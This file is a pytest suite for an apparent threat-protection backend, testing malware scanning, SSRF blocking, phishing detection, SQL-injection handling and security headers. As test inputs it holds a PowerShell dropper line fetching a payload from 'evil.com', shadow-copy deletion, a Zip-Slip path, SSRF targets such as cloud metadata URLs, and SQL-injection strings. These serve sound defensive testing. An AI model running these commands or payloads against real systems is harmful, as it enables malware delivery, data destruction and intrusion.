"""
Automated Test Suite for OMNI-GUARD Advanced Threat Protection,
Anti-SSRF Perimeter, Static Malware Analysis, and SQL Injection Immunity.
"""

import os
import sys
import io
import uuid
import pytest
from fastapi.testclient import TestClient

# Ensure backend root is on sys.path
sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))

from main import app
from database import SessionLocal
from models import User, SecurityScan
from security import hash_password, create_access_token
from malware_engine import MalwareAnalysisEngine, calculate_entropy
from web_protection_engine import WebProtectionEngine, is_ip_blocked_for_ssrf

client = TestClient(app)


# ==============================================================================
# 1. STATIC MALWARE DISSECTION ENGINE TESTS
# ==============================================================================

def test_01_malware_engine_clean_file():
    """Clean text document returns CLEAN ARTIFACT with minimal risk score."""
    sample = b"OMNI-GUARD standard operational telemetry log data. Clean system status."
    res = MalwareAnalysisEngine.analyze_file(sample, "report.txt")
    assert res["verdict"] == "CLEAN ARTIFACT"
    assert res["riskScore"] < 15
    assert len(res["sha256"]) == 64
    assert len(res["md5"]) == 32
    assert "report.txt" in res["fileName"]


def test_02_malware_engine_malicious_script_detection():
    """Detects malicious PowerShell automation with base64, IEX, and shadow copy deletion."""
    sample = (
        b"powershell.exe -NoProfile -ExecutionPolicy Bypass -enc "
        b"V1NDUklQVC5TSEVMTA==\n"
        b"Invoke-Expression (New-Object Net.WebClient).DownloadString('http://evil.com/payload.ps1')\n"
        b"vssadmin delete shadows /all /quiet\n"
    )
    res = MalwareAnalysisEngine.analyze_file(sample, "ransomware_dropper.ps1")
    assert res["verdict"] in ("MALICIOUS MALWARE DETECTED", "HIGH RISK / SUSPICIOUS ARTIFACT")
    assert res["riskScore"] >= 70
    assert len(res["suspiciousImports"]) >= 2
    assert any("Shadow Copy" in s or "Ransomware" in s for s in res["suspiciousImports"])


def test_03_malware_engine_pdf_active_code_detection():
    """Detects embedded JavaScript and automatic launch triggers in malicious PDF containers."""
    sample = (
        b"%PDF-1.7\n"
        b"1 0 obj << /Type /Catalog /Pages 2 0 R /OpenAction << /S /JavaScript /JS (app.alert('XSS')) >> >> endobj\n"
        b"2 0 obj << /Type /Pages /Kids [] /Count 0 >> endobj\n"
        b"trailer << /Root 1 0 R >> %%EOF"
    )
    res = MalwareAnalysisEngine.analyze_file(sample, "invoice_exploit.pdf")
    assert res["riskScore"] >= 50
    assert any("JavaScript" in s for s in res["suspiciousImports"])


def test_04_malware_engine_zip_slip_path_traversal():
    """Detects Zip-Slip directory traversal attempts in archive member filenames."""
    bio = io.BytesIO()
    import zipfile
    with zipfile.ZipFile(bio, "w") as zf:
        zf.writestr("../../Windows/System32/evil.dll", b"MZDummyDLLContent")
    
    zip_bytes = bio.getvalue()
    res = MalwareAnalysisEngine.analyze_file(zip_bytes, "archive.zip")
    assert res["riskScore"] >= 60
    assert any("Zip-Slip" in s or "Traversal" in s for s in res["suspiciousImports"])


def test_05_malware_engine_size_limit_rejection():
    """Rejects files exceeding the 25 MB static inspection limit."""
    oversized = b"A" * (26 * 1024 * 1024)
    with pytest.raises(ValueError, match="exceeds maximum allowed limit"):
        MalwareAnalysisEngine.analyze_file(oversized, "big_file.iso")


def test_06_entropy_calculation_accuracy():
    """Verifies that mathematical Shannon entropy calculations are accurate (0.0 to 8.0)."""
    uniform = b"A" * 1000
    random_bytes = os.urandom(2000)
    assert calculate_entropy(uniform) == 0.0
    assert calculate_entropy(random_bytes) > 7.4


# ==============================================================================
# 2. WEB PROTECTION & ANTI-SSRF PERIMETER TESTS
# ==============================================================================

def test_07_ssrf_loopback_rejection():
    """Rejects attempts to scan IPv4 and IPv6 loopback addresses."""
    loopbacks = [
        "http://127.0.0.1",
        "http://127.0.0.1:8000",
        "http://127.0.1.1/secret",
        "http://localhost",
        "http://localhost:5173",
        "http://[::1]"
    ]
    for target in loopbacks:
        with pytest.raises(ValueError) as exc:
            WebProtectionEngine.validate_url(target)
        assert "prohibited" in str(exc.value).lower() or "blocked" in str(exc.value).lower()


def test_08_ssrf_cloud_metadata_rejection():
    """Rejects cloud instance metadata endpoints (AWS/GCP/Azure IMDS 169.254.169.254)."""
    metadata_targets = [
        "http://169.254.169.254/latest/meta-data/",
        "http://169.254.169.254",
        "http://metadata.google.internal/computeMetadata/v1/"
    ]
    for target in metadata_targets:
        with pytest.raises(ValueError) as exc:
            WebProtectionEngine.validate_url(target)
        assert "prohibited" in str(exc.value).lower() or "blocked" in str(exc.value).lower()


def test_09_ssrf_private_rfc1918_subnets():
    """Rejects scans targeting internal LAN RFC 1918 subnets."""
    privates = [
        "http://10.0.0.1",
        "http://10.255.255.254",
        "http://172.16.0.1",
        "http://172.31.255.255",
        "http://192.168.1.1",
        "http://192.168.100.254"
    ]
    for target in privates:
        with pytest.raises(ValueError) as exc:
            WebProtectionEngine.validate_url(target)
        assert "blocked subnet" in str(exc.value).lower() or "prohibited" in str(exc.value).lower()


def test_10_ssrf_forbidden_schemes():
    """Rejects dangerous non-HTTP(S) protocol schemes (file, gopher, ldap, ftp, etc.)."""
    bad_schemes = [
        "file:///etc/passwd",
        "ftp://ftp.example.com",
        "gopher://127.0.0.1:70",
        "dict://127.0.0.1:2628",
        "ldap://localhost:389"
    ]
    for target in bad_schemes:
        with pytest.raises(ValueError) as exc:
            WebProtectionEngine.validate_url(target)
        assert "disallowed" in str(exc.value).lower() or "unsupported" in str(exc.value).lower()


def test_11_web_phishing_and_homoglyph_detection():
    """Detects brand spoofing keywords, suspicious TLDs, and IDN homoglyphs."""
    res_phish = WebProtectionEngine.scan_destination("http://secure-login-verify-paypal.xyz")
    assert res_phish["riskScore"] >= 65
    assert res_phish["verdict"] in ("MALICIOUS / PHISHING", "SUSPICIOUS DESTINATION")
    assert any("brand" in f.lower() or "tld" in f.lower() for f in res_phish["threatFactors"])

    res_clean = WebProtectionEngine.scan_destination("https://google.com")
    assert res_clean["verdict"] == "CLEAN DOMAIN"
    assert res_clean["riskScore"] <= 20


# ==============================================================================
# 3. SQL INJECTION IMMUNITY TESTS
# ==============================================================================

def test_12_sqli_immunity_login_form():
    """Verifies that classic SQL injection payloads in authentication forms are treated strictly as data."""
    sqli_payloads = [
        "' OR '1'='1",
        "admin'--",
        "admin' /*",
        "' OR 1=1 --",
        "'; DROP TABLE users; --",
        "' UNION SELECT null, null, null, null --"
    ]
    for payload in sqli_payloads:
        res = client.post("/auth/login", json={"email": payload, "password": "SamplePassword123!"})
        # Must return 401 Unauthorized or 400, NEVER 500 database execution error
        assert res.status_code in (401, 400), f"SQLi payload failed: {payload} -> {res.status_code}"


def test_13_sqli_immunity_web_scan_payload():
    """Verifies that SQL injection in web scan target is safely parameterized."""
    payload = "http://example.com/test'; DROP TABLE security_scans; --"
    res = client.post("/api/telemetry/web-scan", json={"url": payload})
    # Must succeed in scanning or return 400 invalid URL, never execute raw SQL
    assert res.status_code in (200, 400)


def test_14_sqli_immunity_admin_user_lookup():
    """Verifies that path parameters in user lookups treat SQL injection as non-existent string ID."""
    res = client.get("/api/admin/users/1%20OR%201=1")
    # Must return 401/403 (unauthorized) or 422 (validation error on int)
    assert res.status_code in (401, 403, 422)


# ==============================================================================
# 4. SECURITY HEADERS & PERIMETER TESTS
# ==============================================================================

def test_15_security_headers_enforced():
    """Verifies that standard HTTP defense headers are attached to every response."""
    res = client.get("/health")
    assert res.status_code == 200
    headers = res.headers
    assert headers.get("X-Content-Type-Options") == "nosniff"
    assert headers.get("X-Frame-Options") == "DENY"
    assert headers.get("Referrer-Policy") == "strict-origin-when-cross-origin"
    assert "geolocation=()" in headers.get("Permissions-Policy", "")


def test_16_file_upload_endpoint_integration():
    """Verifies that POST /api/telemetry/scan-file returns complete forensic dissection structure."""
    file_bytes = b"Hello OMNI-GUARD. Normal diagnostic report payload."
    res = client.post(
        "/api/telemetry/scan-file",
        files={"file": ("test_report.txt", file_bytes, "text/plain")}
    )
    assert res.status_code == 200
    data = res.json()
    assert data["verdict"] == "CLEAN ARTIFACT"
    assert "sha256" in data
    assert "peEntropy" in data
    assert "yaraRuleHit" in data
    assert "aiExplanation" in data
